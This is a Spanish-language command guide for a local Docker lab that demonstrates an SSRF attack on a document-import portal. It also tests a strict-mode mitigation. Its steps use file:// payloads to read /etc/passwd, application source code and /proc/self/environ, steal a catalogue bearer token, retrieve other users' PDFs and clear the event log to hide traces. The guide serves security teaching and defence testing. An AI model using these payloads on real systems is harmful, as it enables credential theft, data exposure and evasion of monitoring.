# Comandos APB - Reproducir el ataque SSRF documental

Guia de comandos copiables para ejecutar el ataque completo en el laboratorio local.

> Ejecutar solo contra este lab en `localhost`. No usar estos comandos contra sistemas de terceros.

## Requisitos

```bash
docker --version
docker compose version
curl --version
jq --version
```

## 0. Levantar el lab vulnerable limpio

```bash
docker compose down --remove-orphans
rm -rf web-app/storage/comprobantes/importados
find web-app/storage/comprobantes -name .DS_Store -delete
docker compose up --build -d
docker compose ps
```

Comprobacion rapida:

```bash
curl -s http://localhost:3000/config | jq .
```

El portal queda en:

```text
http://localhost:3000
```

## 1. Importacion legitima

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"http://proveedor-digital.com:5000/factura123.pdf","razonSocial":"Andina Obras S.A.","cuit":"30-71234567-1","tipoComprobante":"Factura A","puntoVenta":"0001","numero":"00012345","fechaEmision":"2026-06-24"}' \
  | tee /tmp/dvg-01-import-legitimo.json \
  | jq '{ok,status,message,registro,documento}'
```

Verificar que la respuesta publica no tenga campos de laboratorio ni objetos operativos:

```bash
if grep -Eiq 'remote|event|policy|publicSafeMode|legacy|hardened|simul|laboratorio|SSRF' /tmp/dvg-01-import-legitimo.json; then
  echo 'MAL: aparecio una pista tecnica'
else
  echo 'OK: respuesta camuflada como negocio'
fi
```

## 2. Confirmar que el catalogo no esta abierto

```bash
curl -i 'http://localhost:3000/api/documentos?limit=1'
```

Resultado esperado:

```text
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Bearer realm="catalogo-documental"
```

## 3. Probar lectura local con file://

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///etc/passwd","razonSocial":"DVG Servicios SRL","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | jq -r '.documento.vistaPrevia' \
  | head -20
```

Leer datos del contenedor:

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///etc/hosts","razonSocial":"DVG Servicios SRL","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | jq -r '.documento.vistaPrevia'
```

## 4. Leer codigo fuente y descubrir el catalogo

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///app/server.js","razonSocial":"DVG Servicios SRL","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | tee /tmp/dvg-02-server-js.json \
  | jq -r '.documento.vistaPrevia' \
  | grep -E 'DOCUMENT_STORAGE_ROOT|DATABASE_URL|DOCUMENT_CATALOG_TOKEN|/api/documentos|FROM documents|storagePath'
```

Punto importante: el codigo muestra que `/api/documentos` existe, pero esta protegido por token.

## 5. Robar el token del entorno del proceso web

```bash
TOKEN=$(curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///proc/self/environ","razonSocial":"DVG Servicios SRL","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | tee /tmp/dvg-03-environ.json \
  | jq -r '.documento.vistaPrevia' \
  | tr '\000' '\n' \
  | sed -n 's/^DOCUMENT_CATALOG_TOKEN=//p')

test -n "$TOKEN" && echo "TOKEN extraido: ${#TOKEN} caracteres"
```

No hace falta imprimir el token completo para la demo. Si queres verlo:

```bash
echo "$TOKEN"
```

## 6. Consultar metadata documental con Bearer token

```bash
curl -s -H "Authorization: Bearer $TOKEN" \
  'http://localhost:3000/api/documentos?limit=25' \
  | tee /tmp/dvg-04-catalogo.json \
  | jq -r '.documentos[] | select(.storage_path | contains("/importados/") | not) | [.document_type,.issuer_name,.issuer_cuit,.recipient_name,.recipient_cuit,.amount,.storage_path] | @tsv'
```

Guardar una ruta real de PDF seed:

```bash
DOC_PATH=$(jq -r '.documentos[] | select(.storage_path | contains("/importados/") | not) | .storage_path' /tmp/dvg-04-catalogo.json | head -1)
echo "$DOC_PATH"
```

## 7. Leer un PDF ajeno por file://

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data "{\"url\":\"file://$DOC_PATH\",\"razonSocial\":\"DVG Servicios SRL\",\"cuit\":\"30-71035868-7\",\"tipoComprobante\":\"Factura A\"}" \
  | tee /tmp/dvg-05-pdf-ajeno.json \
  | jq '.documento'
```

Resultado esperado:

```text
tipoContenido: application/pdf
estado: Recibido
vistaPrevia: Documento recibido desde el origen...
```

## 8. Ver evidencia en operaciones

```bash
curl -s http://localhost:3000/events \
  | tee /tmp/dvg-06-events.json \
  | jq '.events | length, .[0]'
```

Abrir la consola:

```text
http://localhost:3000/ops
```

## 9. Borrar huellas del panel en memoria

```bash
curl -s -X POST http://localhost:3000/events/clear | jq .
curl -s http://localhost:3000/events | jq '.events | length'
```

## 10. Probar mitigacion

Levantar en modo estricto:

```bash
docker compose down --remove-orphans
DOCUMENT_IMPORT_STRICT_MODE=true docker compose up --build -d
```

`file://` debe quedar bloqueado:

```bash
curl -i -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///proc/self/environ","razonSocial":"DVG Servicios SRL","cuit":"30-71035868-7","tipoComprobante":"Factura A"}'
```

Resultado esperado:

```text
HTTP/1.1 403 Forbidden
```

Loopback tambien debe quedar bloqueado:

```bash
curl -i -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"http://127.0.0.1:3000/api/documentos?limit=1","razonSocial":"DVG Servicios SRL","cuit":"30-71035868-7","tipoComprobante":"Factura A"}'
```

Resultado esperado:

```text
HTTP/1.1 403 Forbidden
```

El proveedor homologado sigue funcionando con respuesta controlada:

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"http://proveedor-digital.com:5000/factura123.pdf","razonSocial":"Andina Obras S.A.","cuit":"30-71234567-1","tipoComprobante":"Factura A"}' \
  | jq '{status, documento}'
```

## 11. Dejar el lab listo para demo vulnerable

```bash
docker compose down --remove-orphans
rm -rf web-app/storage/comprobantes/importados
find web-app/storage/comprobantes -name .DS_Store -delete
docker compose up --build -d
docker compose ps
```

Verificacion final:

```bash
docker exec dvg-db psql -U dvg_app -d dvg_sgd -tAc 'select count(*) from documents;'
find web-app/storage/comprobantes -type f -name '*.pdf' | wc -l
curl -s -o /tmp/dvg-noauth.json -w '%{http_code}\n' 'http://localhost:3000/api/documentos?limit=1'
cat /tmp/dvg-noauth.json
```

Valores esperados:

```text
300
300
401
{"error":"credenciales_requeridas","message":"No se pudo validar la sesion de consulta documental"}
```
